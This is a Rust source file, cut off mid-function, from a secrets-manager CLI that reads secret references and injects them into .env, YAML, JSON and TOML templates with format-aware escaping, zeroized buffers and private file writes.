//! `dern read`, `dern inject`, and `dern run`.

use std::collections::BTreeMap;
use std::io::{IsTerminal as _, Read as _};
use std::path::{Path, PathBuf};

use anyhow::{Context as _, Result, bail};
use clap::ValueEnum;
use dern_core::env_policy::{validate_env, validate_name};
use dern_core::ports::{Clock as _, SystemClock};
use zeroize::{Zeroize as _, Zeroizing};

use crate::context::{
    Ctx, print_json, print_warnings, resolve_vault, sanitize_terminal,
    sanitize_terminal_keep_newlines, write_private_atomic,
};
use crate::masking::{spawn_env_masked, zeroize_env_map};
use crate::secret_ref::{
    EngineSecretResolver, ResolveError, SecretAttribute, SecretRef, resolve_with_agent,
    resolve_with_ctx,
};

/// Maximum template/env-file input size (16 MiB).
const MAX_TEMPLATE_BYTES: usize = 16 * 1024 * 1024;

/// Template syntax mode for `dern inject`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, ValueEnum)]
pub enum InjectFormat {
    /// Detect format from `--out-file` or `--in-file` extension (`raw` for stdin).
    #[default]
    Auto,
    /// Substitute resolved values verbatim without escaping or quoting.
    Raw,
    /// Preserve `.env` quoting/escaping rules.
    Env,
    /// Preserve YAML scalar/string syntax.
    Yaml,
    /// Preserve JSON string escaping/quoting.
    Json,
    /// Preserve TOML string escaping/quoting.
    Toml,
}

impl InjectFormat {
    /// Resolves `Auto` using `out_file` then `in_file` extensions.
    #[must_use]
    pub fn resolve(self, out_file: Option<&Path>, in_file: Option<&Path>) -> Self {
        if self != Self::Auto {
            return self;
        }
        for path in [out_file, in_file].into_iter().flatten() {
            if let Some(detected) = detect_format_from_path(path) {
                return detected;
            }
        }
        Self::Raw
    }
}

fn detect_format_from_path(path: &Path) -> Option<InjectFormat> {
    let name = path.file_name()?.to_str()?;
    let stripped = name
        .strip_suffix(".tpl")
        .or_else(|| name.strip_suffix(".tmpl"))
        .or_else(|| name.strip_suffix(".template"))
        .unwrap_or(name);
    let lower = stripped.to_ascii_lowercase();
    if lower == ".env" || lower.starts_with(".env.") {
        return Some(InjectFormat::Env);
    }
    let ext = Path::new(stripped)
        .extension()?
        .to_str()?
        .to_ascii_lowercase();
    match ext.as_str() {
        "json" => Some(InjectFormat::Json),
        "yaml" | "yml" => Some(InjectFormat::Yaml),
        "toml" => Some(InjectFormat::Toml),
        "env" => Some(InjectFormat::Env),
        _ => None,
    }
}

/// Runs `dern read <dern://...>`.
pub async fn read(
    ctx: &Ctx,
    reference: &str,
    out_file: Option<&Path>,
    no_newline: bool,
) -> Result<i32> {
    let parsed = SecretRef::parse(reference)?;
    let val = resolve_with_ctx(ctx, &parsed)
        .await
        .map_err(ResolveError::into_anyhow)?;

    if let Some(path) = out_file {
        let _ = no_newline;
        let bytes = Zeroizing::new(val.as_bytes().to_vec());
        write_private_atomic(path, &bytes)?;
        if ctx.is_json() {
            print_json(&serde_json::json!({
                "reference": parsed.canonical_uri(),
                "outFile": path.display().to_string(),
                "bytes": val.len(),
            }))?;
        } else {
            eprintln!("Wrote {} byte(s) to {} (0600).", val.len(), path.display());
        }
        return Ok(0);
    }

    if ctx.is_json() {
        let out = serde_json::json!({
            "reference": parsed.canonical_uri(),
            "vault": parsed.vault,
            "item": parsed.item,
            "field": parsed.field,
            "section": parsed.section,
            "attribute": parsed.attribute.map(SecretAttribute::as_str),
            "value": val.as_str(),
        });
        print_json(&out)?;
        return Ok(0);
    }

    let is_tty = std::io::stdout().is_terminal();
    if is_tty {
        let clean = Zeroizing::new(sanitize_terminal_keep_newlines(&val));
        if no_newline {
            print!("{}", clean.as_str());
        } else {
            println!("{}", clean.as_str());
        }
    } else if no_newline {
        print!("{}", val.as_str());
    } else {
        println!("{}", val.as_str());
    }
    Ok(0)
}

/// Runs `dern inject`.
pub async fn inject(
    ctx: &Ctx,
    in_file: Option<&Path>,
    out_file: Option<&Path>,
    format: InjectFormat,
    allow_empty: bool,
) -> Result<i32> {
    let template = read_template_input(in_file)?;
    let effective_format = format.resolve(out_file, in_file);

    // Collect references first to avoid unnecessary work and verify syntax up front.
    let mut rendered =
        render_template_with_ctx(ctx, &template, effective_format, allow_empty).await?;

    if let Some(path) = out_file {
        write_private_atomic(path, rendered.as_bytes())?;
        let byte_len = rendered.len();
        rendered.zeroize();
        if ctx.is_json() {
            print_json(&serde_json::json!({
                "outFile": path.display().to_string(),
                "format": format_label(effective_format),
                "bytes": byte_len,
            }))?;
        } else {
            eprintln!("Wrote {byte_len} byte(s) to {} (0600).", path.display());
        }
        return Ok(0);
    }

    if ctx.is_json() {
        print_json(&serde_json::json!({
            "format": format_label(effective_format),
            "rendered": rendered.as_str(),
        }))?;
    } else if std::io::stdout().is_terminal() {
        print!("{}", sanitize_terminal_keep_newlines(&rendered));
    } else {
        print!("{}", rendered.as_str());
    }
    rendered.zeroize();
    Ok(0)
}

const fn format_label(fmt: InjectFormat) -> &'static str {
    match fmt {
        InjectFormat::Auto => "auto",
        InjectFormat::Raw => "raw",
        InjectFormat::Env => "env",
        InjectFormat::Yaml => "yaml",
        InjectFormat::Json => "json",
        InjectFormat::Toml => "toml",
    }
}

fn read_template_input(in_file: Option<&Path>) -> Result<Zeroizing<String>> {
    match in_file {
        None => read_stdin_bounded("template from stdin"),
        Some(p) if p == Path::new("-") => read_stdin_bounded("template from stdin"),
        Some(p) => read_regular_file_bounded(p, "template"),
    }
}

fn read_stdin_bounded(what: &str) -> Result<Zeroizing<String>> {
    let mut buf = Zeroizing::new(Vec::new());
    let limit = u64::try_from(MAX_TEMPLATE_BYTES + 1).expect("fits u64");
    std::io::stdin()
        .take(limit)
        .read_to_end(&mut buf)
        .with_context(|| format!("reading {what}"))?;
    if buf.len() > MAX_TEMPLATE_BYTES {
        bail!("{what} exceeds {MAX_TEMPLATE_BYTES} bytes");
    }
    let s = String::from_utf8(std::mem::take(&mut *buf))
        .with_context(|| format!("{what} must be valid UTF-8"))?;
    Ok(Zeroizing::new(s))
}

fn read_regular_file_bounded(path: &Path, what: &str) -> Result<Zeroizing<String>> {
    let meta =
        std::fs::symlink_metadata(path).with_context(|| format!("checking {}", path.display()))?;
    if meta.file_type().is_symlink() {
        bail!("refusing symlink for {what} file {}", path.display());
    }
    if !meta.is_file() {
        bail!("{what} path {} is not a regular file", path.display());
    }
    if meta.len() > u64::try_from(MAX_TEMPLATE_BYTES).expect("fits u64") {
        bail!(
            "{what} file {} exceeds {MAX_TEMPLATE_BYTES} bytes",
            path.display()
        );
    }
    let raw = std::fs::read_to_string(path)
        .with_context(|| format!("reading {what} {}", path.display()))?;
    Ok(Zeroizing::new(raw))
}

async fn render_template_with_ctx(
    ctx: &Ctx,
    template: &str,
    format: InjectFormat,
    allow_empty: bool,
) -> Result<Zeroizing<String>> {
    // Only unlock agent / keyring / engine if the template actually contains a `dern://` placeholder.
    if !template_has_dern_placeholders(template)? {
        return Ok(Zeroizing::new(template.to_owned()));
    }
    let now_secs = SystemClock.now();
    if let Some(mut client) = ctx.agent_session().await? {
        return render_template_with_agent(&mut client, template, format, allow_empty, now_secs)
            .await;
    }

    let (engine, _) = ctx.engine().await?;
    let mut resolver = EngineSecretResolver::new(&engine);
    render_template_with_engine(&mut resolver, template, format, allow_empty, now_secs).await
}

fn template_has_dern_placeholders(template: &str) -> Result<bool> {
    let mut rest = template;
    while let Some(open) = rest.find("{{") {
        let after_open = &rest[open + 2..];
        if let Some(close) = after_open.find("}}") {
            let inner = after_open[..close].trim();
            if inner
                .get(..7)
                .is_some_and(|p| p.eq_ignore_ascii_case("dern://"))
            {
                let _ = SecretRef::parse(inner)?;
                return Ok(true);
            }
            rest = &after_open[close + 2..];
        } else {
            if after_open
                .trim_start()
                .get(..7)
                .is_some_and(|p| p.eq_ignore_ascii_case("dern://"))
            {
                bail!("unclosed `{{{{ dern://...` placeholder in template");
            }
            break;
        }
    }
    Ok(false)
}

async fn render_template_with_agent(
    client: &mut dern_agent::AgentClient,
    template: &str,
    format: InjectFormat,
    allow_empty: bool,
    now_secs: u64,
) -> Result<Zeroizing<String>> {
    let mut out = Zeroizing::new(String::with_capacity(template.len()));
    let mut idx = 0usize;
    while let Some(rel_open) = template[idx..].find("{{") {
        let open = idx + rel_open;
        let after_open = open + 2;
        let Some(rel_close) = template[after_open..].find("}}") else {
            if template[after_open..]
                .trim_start()
                .get(..7)
                .is_some_and(|p| p.eq_ignore_ascii_case("dern://"))
            {
                bail!("unclosed `{{{{ dern://...` placeholder in template");
            }
            break;
        };
        let close = after_open + rel_close;
        let inner = template[after_open..close].trim();
        if !inner
            .get(..7)
            .is_some_and(|p| p.eq_ignore_ascii_case("dern://"))
        {
            out.push_str(&template[idx..close + 2]);
            idx = close + 2;
            continue;
        }
        let parsed = SecretRef::parse(inner)?;
        let val = match resolve_with_agent(client, &parsed, now_secs).await {
            Ok(v) => v,
            Err(e) if allow_empty && e.is_unresolved() => Zeroizing::new(String::new()),
            Err(e) => return Err(e.into_anyhow()),
        };
        out.push_str(&template[idx..open]);
        let formatted = format_injected_value(template, open, close + 2, &val, format)?;
        out.push_str(&formatted);
        idx = close + 2;
    }
    out.push_str(&template[idx..]);
    Ok(out)
}

/// Renders `template` replacing `{{ dern://... }}` placeholders via `resolver`,
/// preserving syntax for `format`.
pub async fn render_template_with_engine<N, T, C>(
    resolver: &mut EngineSecretResolver<'_, N, T, C>,
    template: &str,
    format: InjectFormat,
    allow_empty: bool,
    now_secs: u64,
) -> Result<Zeroizing<String>>
where
    N: dern_core::ports::Network,
    T: dern_core::ports::TrustStore,
    C: dern_core::ports::Clock,
{
    let mut out = Zeroizing::new(String::with_capacity(template.len()));
    let mut idx = 0usize;
    while let Some(rel_open) = template[idx..].find("{{") {
        let open = idx + rel_open;
        let after_open = open + 2;
        let Some(rel_close) = template[after_open..].find("}}") else {
            if template[after_open..]
                .trim_start()
                .get(..7)
                .is_some_and(|p| p.eq_ignore_ascii_case("dern://"))
            {
                bail!("unclosed `{{{{ dern://...` placeholder in template");
            }
            break;
        };
        let close = after_open + rel_close;
        let inner = template[after_open..close].trim();
        if !inner
            .get(..7)
            .is_some_and(|p| p.eq_ignore_ascii_case("dern://"))
        {
            out.push_str(&template[idx..close + 2]);
            idx = close + 2;
            continue;
        }
        let parsed = SecretRef::parse(inner)?;
        let val = match resolver.resolve_ref(&parsed, now_secs).await {
            Ok(v) => v,
            Err(e) if allow_empty && e.is_unresolved() => Zeroizing::new(String::new()),
            Err(e) => return Err(e.into_anyhow()),
        };
        out.push_str(&template[idx..open]);
        let formatted = format_injected_value(template, open, close + 2, &val, format)?;
        out.push_str(&formatted);
        idx = close + 2;
    }
    out.push_str(&template[idx..]);
    Ok(out)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum QuoteState {
    Unquoted,
    Double,
    Single,
    TomlMultilineDouble,
    TomlMultilineSingle,
}

fn json_quote_state_before(prefix: &str) -> QuoteState {
    let mut in_string = false;
    let mut escape = false;
    for ch in prefix.chars() {
        if escape {
            escape = false;
            continue;
        }
        if in_string {
            if ch == '\\' {
                escape = true;
            } else if ch == '"' {
                in_string = false;
            }
        } else if ch == '"' {
            in_string = true;
        }
    }
    if in_string {
        QuoteState::Double
    } else {
        QuoteState::Unquoted
    }
}

fn toml_quote_state_before(prefix: &str) -> QuoteState {
    let chars: Vec<char> = prefix.chars().collect();
    let mut i = 0usize;
    let mut state = QuoteState::Unquoted;
    let mut in_comment = false;
    while i < chars.len() {
        if in_comment {
            if chars[i] == '\n' {
                in_comment = false;
            }
            i += 1;
            continue;
        }
        match state {
            QuoteState::Unquoted => {
                if chars[i] == '#' {
                    in_comment = true;
                    i += 1;
                } else if i + 2 < chars.len()
                    && chars[i] == '"'
                    && chars[i + 1] == '"'
                    && chars[i + 2] == '"'
                {
                    state = QuoteState::TomlMultilineDouble;
                    i += 3;
                } else if i + 2 < chars.len()
                    && chars[i] == '\''
                    && chars[i + 1] == '\''
                    && chars[i + 2] == '\''
                {
                    state = QuoteState::TomlMultilineSingle;
                    i += 3;
                } else if chars[i] == '"' {
                    state = QuoteState::Double;
                    i += 1;
                } else if chars[i] == '\'' {
                    state = QuoteState::Single;
                    i += 1;
                } else {
                    i += 1;
                }
            }
            QuoteState::Double => {
                if chars[i] == '\\' {
                    i += 2;
                } else if chars[i] == '"' {
                    state = QuoteState::Unquoted;
                    i += 1;
                } else {
                    i += 1;
                }
            }
            QuoteState::Single => {
                if chars[i] == '\'' {
                    state = QuoteState::Unquoted;
                }
                i += 1;
            }
            QuoteState::TomlMultilineDouble => {
                if chars[i] == '\\' {
                    i += 2;
                } else if i + 2 < chars.len()
                    && chars[i] == '"'
                    && chars[i + 1] == '"'
                    && chars[i + 2] == '"'
                {
                    state = QuoteState::Unquoted;
                    i += 3;
                } else {
                    i += 1;
                }
            }
            QuoteState::TomlMultilineSingle => {
                if i + 2 < chars.len()
                    && chars[i] == '\''
                    && chars[i + 1] == '\''
                    && chars[i + 2] == '\''
                {
                    state = QuoteState::Unquoted;
                    i += 3;
                } else {
                    i += 1;
                }
            }
        }
    }
    state
}

fn line_quote_state(line_prefix: &str) -> QuoteState {
    let mut state = QuoteState::Unquoted;
    let mut escape = false;
    let mut chars = line_prefix.chars().peekable();
    while let Some(ch) = chars.next() {
        match state {
            QuoteState::Unquoted => {
                if ch == '"' {
                    state = QuoteState::Double;
                } else if ch == '\'' {
                    state = QuoteState::Single;
                }
            }
            QuoteState::Double => {
                if escape {
                    escape = false;
                } else if ch == '\\' {
                    escape = true;
                } else if ch == '"' {
                    state = QuoteState::Unquoted;
                }
            }
            QuoteState::Single => {
                if ch == '\'' {
                    if chars.peek() == Some(&'\'') {
                        let _ = chars.next();
                    } else {
                        state = QuoteState::Unquoted;
                    }
                }
            }
            QuoteState::TomlMultilineDouble | QuoteState::TomlMultilineSingle => {}
        }
    }
    state
}

/// Where a placeholder sits in a YAML document, judged from the text before it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum YamlContext {
    /// Inside a double-quoted scalar.
    Double,
    /// Inside a single-quoted scalar.
    Single,
    /// Inside a comment.
    Comment,
    /// Inside a literal (`|`) or folded (`>`) block scalar. Every further line
    /// of the value needs `indentation` spaces to stay inside it. When
    /// `sets_indentation` is true the placeholder line is the block's first
    /// line, so the value's own leading spaces would set the block's
    /// indentation.
    BlockScalar {
        indentation: usize,
        sets_indentation: bool,
    },
    /// Outside quotes. `node_start` is true when the placeholder begins a new
    /// node, and `in_flow` when it sits inside a `[...]` or `{...}` collection.
    Plain { node_start: bool, in_flow: bool },
    /// Syntax this scanner does not follow, such as an explicit block
    /// indentation indicator or a placeholder that spans lines.
    Unknown,
}

/// Scans the YAML text before a placeholder, across lines, and reports where
/// the placeholder sits. Earlier `{{ ... }}` placeholders count as plain text.
/// Where it cannot tell whether the placeholder begins a node, it says it
/// does not, which is the stricter answer.
#[allow(clippy::too_many_lines)] // one state machine over the YAML text, read top to bottom
fn yaml_context_before(prefix: &str) -> YamlContext {
    #[derive(Clone, Copy, PartialEq, Eq)]
    enum Quote {
        None,
        Double,
        Single,
    }
    let blank = |c: char| c == ' ' || c == '\t';
    let mut quote = Quote::None;
    let mut flow_depth = 0usize;
    let mut node_start = true;
    // A plain scalar is open and may continue on a more indented line.
    let mut plain_open = false;
    let mut plain_line_indentation = 0usize;
    // The last token was a quoted scalar or a flow collection, after which a
    // flow mapping may put `:` right next to it.
    let mut after_json_like = false;
    let mut in_comment = false;
    // A block scalar: the column of its parent node, and the indentation of
    // its content once its first line fixes it.
    let mut block: Option<(usize, Option<usize>)> = None;
    let mut pending_block: Option<usize> = None;

    let lines: Vec<&str> = prefix.split('\n').collect();
    let last_line = lines.len() - 1;
    for (number, line) in lines.iter().enumerate() {
        let placeholder_line = number == last_line;
        let indentation = line.len() - line.trim_start_matches(' ').len();
        in_comment = false;
        if let Some(parent) = pending_block.take() {
            block = Some((parent, None));
        }
        if let Some((parent, content)) = block {
            if !placeholder_line && line.trim().is_empty() {
                continue;
            }
            let inside = match content {
                None => indentation > parent,
                Some(content) => indentation >= content,
            };
            if inside {
                if placeholder_line {
                    return YamlContext::BlockScalar {
                        indentation,
                        sets_indentation: content.is_none() && line.chars().all(|c| c == ' '),
                    };
                }
                if content.is_none() {
                    block = Some((parent, Some(indentation)));
                }
                continue;
            }
            block = None;
            node_start = true;
            plain_open = false;
            after_json_like = false;
        } else if number > 0 && quote == Quote::None && flow_depth == 0 {
            if !placeholder_line && line.trim().is_empty() {
                continue;
            }
            // In block context a new line begins a node unless it continues
            // a plain scalar from a less indented line.
            if plain_open && indentation > plain_line_indentation {
                node_start = false;
            } else {
                node_start = true;
                plain_open = false;
                after_json_like = false;
            }
        }

        let chars: Vec<char> = line.chars().collect();
        let mut parent_column = indentation;
        let mut previous: Option<char> = None;
        let mut index = 0usize;
        while index < chars.len() {
            let ch = chars[index];
            let next = chars.get(index + 1).copied();
            // At the end of a line before the placeholder, a line break
            // follows; on the placeholder line, the value follows.
            let next_blank = next.map_or(!placeholder_line, blank);
            if in_comment {
                break;
            }
            if ch == '{' && next == Some('{') {
                let Some(close) = chars[index + 2..]
                    .windows(2)
                    .position(|pair| pair == ['}', '}'])
                else {
                    return YamlContext::Unknown;
                };
                if quote == Quote::None {
                    if node_start {
                        parent_column = index;
                        plain_line_indentation = indentation;
                    }
                    node_start = false;
                    plain_open = true;
                    after_json_like = false;
                }
                index += close + 4;
                previous = Some('}');
                continue;
            }
            match quote {
                Quote::Double => {
                    if ch == '\\' {
                        index += 2;
                        previous = None;
                        continue;
                    }
                    if ch == '"' {
                        quote = Quote::None;
                        after_json_like = true;
                    }
                }
                Quote::Single => {
                    if ch == '\'' {
                        if next == Some('\'') {
                            index += 2;
                            continue;
                        }
                        quote = Quote::None;
                        after_json_like = true;
                    }
                }
                Quote::None => {
                    if blank(ch) {
                    } else if ch == '#' && previous.is_none_or(blank) {
                        in_comment = true;
                        plain_open = false;
                    } else if index == 0
                        && flow_depth == 0
                        && (line.starts_with("---") || line.starts_with("..."))
                        && chars.get(3).is_none_or(|&c| blank(c))
                    {
                        node_start = true;
                        plain_open = false;
                        index += 3;
                        previous = None;
                        continue;
                    } else if index == 0 && ch == '%' && flow_depth == 0 {
                        in_comment = true;
                    } else if node_start && (ch == '"' || ch == '\'') {
                        parent_column = index;
                        quote = if ch == '"' {
                            Quote::Double
                        } else {
                            Quote::Single
                        };
                        node_start = false;
                        plain_open = false;
                    } else if node_start && matches!(ch, '-' | '?') && next_blank {
                        parent_column = index;
                    } else if ch == ':'
                        && (next_blank
                            || (flow_depth > 0
                                && (after_json_like
                                    || matches!(next, Some(',' | '[' | ']' | '{' | '}')))))
                    {
                        node_start = true;
                        plain_open = false;
                        after_json_like = false;
                    } else if node_start && flow_depth == 0 && matches!(ch, '|' | '>') {
                        let header: String = chars[index + 1..].iter().collect();
                        let indicators = header
                            .find(|c: char| !matches!(c, '+' | '-' | '1'..='9'))
                            .unwrap_or(header.len());
                        let rest = &header[indicators..];
                        if placeholder_line
                            || header[..indicators].contains(|c: char| c.is_ascii_digit())
                            || !(rest.trim().is_empty()
                                || (rest.starts_with(blank) && rest.trim_start().starts_with('#')))
                        {
                            return YamlContext::Unknown;
                        }
                        pending_block = Some(parent_column);
                        break;
                    } else if node_start && matches!(ch, '&' | '!') {
                        // An anchor or tag comes before the node it names.
                        while index < chars.len() && !blank(chars[index]) {
                            index += 1;
                        }
                        previous = None;
                        continue;
                    } else if matches!(ch, '[' | '{') && (node_start || flow_depth > 0) {
                        if flow_depth == 0 {
                            parent_column = index;
                        }
                        flow_depth += 1;
                        node_start = true;
                        plain_open = false;
                        after_json_like = false;
                    } else if matches!(ch, ']' | '}') && flow_depth > 0 {
                        flow_depth -= 1;
                        node_start = false;
                        plain_open = false;
                        after_json_like = true;
                    } else if ch == ',' && flow_depth > 0 {
                        node_start = true;
                        plain_open = false;
                        after_json_like = false;
                    } else {
                        if node_start {
                            parent_column = index;
                            plain_line_indentation = indentation;
                            plain_open = true;
                        }
                        node_start = false;
                        after_json_like = false;
                    }
                }
            }
            previous = Some(ch);
            index += 1;
        }
    }
    if in_comment {
        return YamlContext::Comment;
    }
    match quote {
        Quote::Double => YamlContext::Double,
        Quote::Single => YamlContext::Single,
        Quote::None => YamlContext::Plain {
            node_start,
            in_flow: flow_depth > 0,
        },
    }
}

/// Whether the text after a YAML placeholder ends the node the placeholder
/// begins, so the value can be written as a whole, quoted scalar.
fn yaml_suffix_ends_node(suffix: &str, in_flow: bool) -> bool {
    let rest = suffix.trim_start_matches([' ', '\t']);
    let mut chars = rest.chars();
    match chars.next() {
        None => true,
        Some('#') => rest.len() < suffix.len(),
        Some(',' | ']' | '}') => in_flow,
        Some(':') => match chars.next() {
            None | Some(' ' | '\t') => true,
            Some(',' | '[' | ']' | '{' | '}') => in_flow,
            Some(_) => false,
        },
        Some(_) => false,
    }
}

/// Whether `val`, written as it is into plain YAML text between `previous`
/// and `next` (the characters around the placeholder on its line, `None` at
/// the start, after indentation, or at the end of the line), could end
/// the scalar or start other syntax. `suffix_ends_node` says whether the text
/// after the placeholder ends the node. Inside a flow collection, flow
/// indicators would add elements or keys; in block context they are text.
fn yaml_plain_text_is_unsafe(
    val: &str,
    in_flow: bool,
    node_start: bool,
    previous: Option<char>,
    next: Option<char>,
    suffix_ends_node: bool,
) -> bool {
    if val.is_empty() {
        return false;
    }
    if has_line_break_or_control(val) {
        return true;
    }
    if in_flow && val.contains([',', '[', ']', '{', '}']) {
        return true;
    }
    let blank = |c: char| c == ' ' || c == '\t';
    let mut window = Zeroizing::new(String::with_capacity(val.len() + 2));
    window.push(previous.unwrap_or(' '));
    window.push_str(val);
    window.push(next.unwrap_or(' '));
    if window.contains(": ")
        || window.contains(":\t")
        || window.contains(" #")
        || window.contains("\t#")
    {
        return true;
    }
    if in_flow
        && window
            .as_bytes()
            .windows(2)
            .any(|pair| pair[0] == b':' && matches!(pair[1], b',' | b'[' | b']' | b'{' | b'}'))
    {
        return true;
    }
    // Where the value may open the scalar, its first character must not be
    // an indicator, and where it may also be the whole scalar it must not
    // read as another type. At the start of a line the scanner may not know
    // that a node begins there, so the line start counts as one.
    if node_start || previous.is_none() {
        if val.starts_with(|c: char| {
            blank(c)
                || matches!(
                    c,
                    '-' | '?'
                        | ':'
                        | ','
                        | '['
                        | ']'
                        | '{'
                        | '}'
                        | '#'
                        | '&'
                        | '*'
                        | '!'
                        | '|'
                        | '>'
                        | '\''
                        | '"'
                        | '%'
                        | '@'
                        | '`'
                )
        }) {
            return true;
        }
        if suffix_ends_node && yaml_needs_quoting(val) {
            return true;
        }
    }
    false
}

/// Whether `val` holds only characters that are text wherever they stand in
/// YAML, for placeholders whose context the scanner cannot follow.
fn yaml_value_is_inert(val: &str) -> bool {
    val.chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | '+' | '/' | '='))
}

/// Writes `val` into a block scalar, indenting each further line so that it
/// stays inside the block.
fn format_yaml_block_scalar_value(
    val: &str,
    indentation: usize,
    sets_indentation: bool,
) -> Result<Zeroizing<String>> {
    if val
        .chars()
        .any(|c| (c.is_control() && c != '\n' && c != '\t') || matches!(c, '\u{2028}' | '\u{2029}'))
    {
        bail!(
            "cannot inject secret with carriage returns, Unicode line separators or control characters into a YAML block scalar"
        );
    }
    if sets_indentation
        && val
            .split('\n')
            .find(|line| !line.trim().is_empty())
            .is_some_and(|line| line.starts_with(' '))
    {
        bail!(
            "cannot inject secret starting with spaces as the first line of a YAML block scalar; put text before the placeholder or add an indentation indicator"
        );
    }
    let mut out = Zeroizing::new(String::with_capacity(val.len()));
    for (number, line) in val.split('\n').enumerate() {
        if number > 0 {
            out.push('\n');
            for _ in 0..indentation {
                out.push(' ');
            }
        }
        out.push_str(line);
    }
    Ok(out)
}

fn escape_basic_inner(val: &str, escape_newlines: bool) -> Zeroizing<String> {
    escape_double_quoted_inner(val, escape_newlines, true)
}

/// Escapes `val` for a double-quoted .env value. Shells and dotenv parsers
/// decode no `\u` escapes and break lines only on ASCII line breaks, so
/// non-ASCII control characters and the Unicode line and paragraph
/// separators stay as they are.
fn escape_env_double_inner(val: &str) -> Zeroizing<String> {
    escape_double_quoted_inner(val, true, false)
}

fn escape_double_quoted_inner(
    val: &str,
    escape_newlines: bool,
    escape_unicode_breaks: bool,
) -> Zeroizing<String> {
    use std::fmt::Write as _;
    let mut out = Zeroizing::new(String::with_capacity(val.len()));
    for ch in val.chars() {
        match ch {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '\n' if escape_newlines => out.push_str("\\n"),
            '\r' if escape_newlines => out.push_str("\\r"),
            '\t' if escape_newlines => out.push_str("\\t"),
            '\n' | '\t' => out.push(ch),
            '\r' => out.push_str("\\r"),
            c if c.is_ascii_control()
                || (escape_unicode_breaks
                    && (c.is_control() || matches!(c, '\u{2028}' | '\u{2029}'))) =>
            {
                let _ = write!(out, "\\u{:04X}", c as u32);
            }
            c => out.push(c),
        }
    }
    out
}

/// Whether `val` holds a line break or control character, including the
/// Unicode line and paragraph separators that YAML 1.1 parsers break lines on.
/// Such a value cannot sit inside unquoted or single-quoted text without
/// starting a new line, and so a new key, in the rendered file.
fn has_line_break_or_control(val: &str) -> bool {
    val.chars()
        .any(|c| c.is_control() || matches!(c, '\u{2028}' | '\u{2029}'))
}

fn yaml_needs_quoting(val: &str) -> bool {
    if val.is_empty() {
        return true;
    }
    if val.trim() != val {
        return true;
    }
    let lower = val.to_ascii_lowercase();
    if matches!(
        lower.as_str(),
        "true" | "false" | "null" | "~" | "yes" | "no" | "on" | "off"
    ) {
        return true;
    }
    if let Some(first) = val.chars().next()
        && matches!(
            first,
            '-' | '?'
                | ':'
                | ','
                | '['
                | ']'
                | '{'
                | '}'
                | '#'
                | '&'
                | '*'
                | '!'
                | '|'
                | '>'
                | '\''
                | '"'
                | '%'
                | '@'
                | '`'
        )
    {
        return true;
    }
    // Flow indicators would end the scalar, or add elements or keys, inside a
    // flow collection such as `[...]` or `{...}`.
    val.contains('\t')
        || val.contains(": ")
        || val.contains(" #")
        || val.ends_with(':')
        || val.contains([',', '[', ']', '{', '}'])
        || has_line_break_or_control(val)
}

/// Whether `val` holds characters that a shell or an interpolating dotenv
/// parser expands inside double quotes.
fn env_has_expansion(val: &str) -> bool {
    val.contains(['$', '`'])
}

/// Whether `val` cannot stand as a bare word in a .env file that a shell
/// sources: whitespace, comments, quotes, escapes, expansions and shell
/// operators all need quoting.
fn env_needs_quoting(val: &str) -> bool {
    val.chars().any(|c| {
        c.is_whitespace()
            || matches!(
                c,
                '#' | '"'
                    | '\''
                    | '\\'
                    | '$'
                    | '`'
                    | ';'
                    | '&'
                    | '|'
                    | '<'
                    | '>'
                    | '('
                    | ')'
                    | '~'
                    | '!'
                    | '*'
                    | '?'
                    | '['
                    | ']'
                    | '{'
                    | '}'
            )
    }) || has_line_break_or_control(val)
}

/// Whether `val` holds an ASCII line break or control character, the only
/// ones that shells and dotenv parsers treat as ending a line.
fn env_has_line_break_or_control(val: &str) -> bool {
    val.chars().any(|c| c.is_ascii_control())
}

/// Whether `val` cannot be written as it is inside an unquoted .env word
/// that follows `previous`: whitespace and line breaks end the word, and
/// quotes, escapes, comments, expansions and shell operators change it.
/// Glob and brace characters stay literal in a shell assignment, but `~`
/// after `=` or `:` expands to a home directory.
fn env_embedded_is_unsafe(val: &str, previous: Option<char>) -> bool {
    val.chars().any(|c| {
        c.is_whitespace()
            || c.is_control()
            || matches!(
                c,
                '#' | '"' | '\'' | '\\' | '$' | '`' | ';' | '&' | '|' | '<' | '>' | '(' | ')'
            )
    }) || val.contains(":~")
        || (val.starts_with('~') && matches!(previous, Some('=' | ':')))
}

/// Quotes a standalone .env value. Values with `$` or a backtick go in single
/// quotes, the only form in which shells and dotenv parsers expand nothing.
fn quote_env_value(val: &str) -> Result<Zeroizing<String>> {
    if !env_has_expansion(val) {
        let mut quoted = Zeroizing::new(String::with_capacity(val.len() + 2));
        quoted.push('"');
        quoted.push_str(&escape_env_double_inner(val));
        quoted.push('"');
        return Ok(quoted);
    }
    if val.contains('\'') || env_has_line_break_or_control(val) {
        bail!(
            "cannot inject secret containing `$` or a backtick together with `'` or a line break into a .env file"
        );
    }
    let mut quoted = Zeroizing::new(String::with_capacity(val.len() + 2));
    quoted.push('\'');
    quoted.push_str(val);
    quoted.push('\'');
    Ok(quoted)
}

fn format_injected_value(
    template: &str,
    ph_start: usize,
    ph_end: usize,
    val: &str,
    format: InjectFormat,
) -> Result<Zeroizing<String>> {
    let line_start = template[..ph_start].rfind('\n').map_or(0, |p| p + 1);
    let line_end = template[ph_end..]
        .find('\n')
        .map_or(template.len(), |p| ph_end + p);
    let line_prefix = &template[line_start..ph_start];
    let line_suffix = &template[ph_end..line_end];

    match format {
        InjectFormat::Auto | InjectFormat::Raw => Ok(Zeroizing::new(val.to_owned())),
        InjectFormat::Json => match json_quote_state_before(&template[..ph_start]) {
            QuoteState::Double => Ok(escape_basic_inner(val, true)),
            QuoteState::Unquoted => Ok(quote_double_escaped(val)),
            _ => unreachable!(),
        },
        InjectFormat::Toml => format_toml_value(template, ph_start, val),
        InjectFormat::Env => match line_quote_state(line_prefix) {
            QuoteState::Double => {
                if env_has_expansion(val) {
                    bail!(
                        "cannot inject secret containing `$` or a backtick into double-quoted .env value; make the placeholder the whole value or use single quotes"
                    );
                }
                Ok(escape_env_double_inner(val))
            }
            QuoteState::Single => {
                if val.contains('\'') {
                    bail!(
                        "cannot inject secret containing `'` into single-quoted .env value; use double quotes"
                    );
                }
                if env_has_line_break_or_control(val) {
                    bail!(
                        "cannot inject multiline/control secret into single-quoted .env value; use double quotes"
                    );
                }
                Ok(Zeroizing::new(val.to_owned()))
            }
            QuoteState::Unquoted => {
                let standalone_rhs = line_prefix.contains('=')
